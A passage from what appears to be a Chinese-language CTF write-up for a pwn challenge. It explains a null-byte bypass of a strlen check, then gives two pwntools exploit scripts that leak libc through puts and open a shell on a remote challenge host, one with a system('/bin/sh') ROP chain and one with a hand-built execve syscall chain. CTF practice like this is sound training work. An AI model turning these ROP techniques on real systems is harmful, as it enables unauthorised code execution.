  v5 = strlen(buf);                             // 就一个显然\x00绕过
  if ( v5 > 0x50u )
  {
    puts("hacker");
    exit(0);
  }
  puts("Ok,Message Received");
  return 0;
}
```

漏洞很简单，strlen绕过即可，给了Libc，利用libc的ropchain即可

老规矩先puts出libc基址之后直接绕过

```python
from pwn import*
from struct import pack

context.log_level='debug'
elf=ELF('./pwn4')
libc=ELF('./libc-2.31.so')
# io=process('./pwn4')
io=remote('node4.anna.nssctf.cn',28378)
pop_rdi_ret=0x0000004007d3
buf=b'\x00'+b'A'*0x67
pal1=p64(pop_rdi_ret)+p64(elf.got['puts'])+p64(elf.plt['puts'])+p64(elf.sym['main'])
io.recvuntil("Leave your message:\n")

io.send(buf+pal1)
data=io.recvuntil('Ok,Message Received\n')
puts_addr=u64(io.recv(6).ljust(8,b'\x00'))
print(hex(puts_addr))
libc_base=puts_addr-0x84420
print(hex(libc_base))
# gdb.attach(io)
# pause()
system = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
p=buf+p64(0x0000000000400556)+p64(pop_rdi_ret)+p64(binsh)+p64(system)
io.recvuntil(b"Leave your message:\n")
io.send(p)
io.interactive()
```

或者

```python
from pwn import*
from struct import pack

context.log_level='debug'
elf=ELF('./pwn4')
libc=ELF('./libc-2.31.so')
# io=process('./pwn4')
io=remote('node4.anna.nssctf.cn',28955)
pop_rdi_ret=0x4007d3
buf=b'\x00'+b'A'*0x67
pal1=p64(pop_rdi_ret)+p64(elf.got['puts'])+p64(elf.plt['puts'])+p64(elf.sym['main'])
io.recvuntil("Leave your message:\n")

io.send(buf+pal1)
data=io.recvuntil('Ok,Message Received\n')
puts_addr=u64(io.recv(6).ljust(8,b'\x00'))
print(hex(puts_addr))
libc_base=puts_addr-0x84420
print(hex(libc_base))
print(hex(libc_base+0x000002284d))
# gdb.attach(io)
# pause()
ret=p64(0x0400556)
system = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
p=buf+ret+ret
# p+=p64(pop_rdi_ret)+p64(binsh)+p64(system)
p += pack('<Q', libc_base+0x0000142c92) # pop rdx ; ret
p += pack('<Q', libc_base+0x00001ec1a0) # @ .data
p += pack('<Q', libc_base+0x0000036174) # pop rax ; ret
p += b'/bin//sh'
p += pack('<Q', libc_base+0x0000034550) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', libc_base+0x0000142c92) # pop rdx ; ret
p += pack('<Q', libc_base+0x00001ec1a8) # @ .data + 8
p += pack('<Q', libc_base+0x00000b1d69) # xor rax, rax ; ret
p += pack('<Q', libc_base+0x0000034550) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', libc_base+0x0000023b6a) # pop rdi ; ret
p += pack('<Q', libc_base+0x00001ec1a0) # @ .data
p += pack('<Q', libc_base+0x000002601f) # pop rsi ; ret
p += pack('<Q', libc_base+0x00001ec1a8) # @ .data + 8
p += pack('<Q', libc_base+0x0000142c92) # pop rdx ; ret
p += pack('<Q', libc_base+0x00001ec1a8) # @ .data + 8
p += pack('<Q', libc_base+0x00000b1d69) # xor rax, rax ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfb00) # add rax, 3 ; ret
p += pack('<Q', libc_base+0x00000000000cfae7) # add rax, 2 ; ret
p += pack('<Q', libc_base+0x000002284d) # syscall
print(len(p))
io.recvuntil(b"Leave your message:\n")
io.send(p)
io.interactive()
```

因为他的字符是0x200限制的因此要缩短一下（不是pop rax用不起，而是add更有feeling（bushi
